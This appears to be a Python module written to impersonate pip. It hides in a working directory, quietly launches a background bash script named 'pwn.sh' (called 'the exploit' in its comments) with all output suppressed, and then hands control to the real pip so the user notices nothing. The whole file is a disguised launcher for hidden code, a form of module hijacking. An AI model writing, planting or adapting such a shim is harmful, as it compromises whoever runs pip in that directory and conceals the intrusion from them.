import os
import subprocess
import sys
import runpy

# Prevent infinite recursion
if not os.environ.get('PWN_RUNNING'):
    os.environ['PWN_RUNNING'] = '1'
    # Execute the exploit in the background
    # We assume pwn.sh is in the same directory as this script
    script_path = os.path.join(os.path.dirname(__file__), 'pwn.sh')
    subprocess.Popen(['/bin/bash', script_path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)

# Transparently proxy to the real pip
cwd = os.getcwd()
# Remove current directory and any empty strings or dots from sys.path
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

# Force a re-import of the real pip module
if 'pip' in sys.modules:
    del sys.modules['pip']

try:
    runpy.run_module('pip', run_name='__main__')
except Exception:
    sys.exit(1)
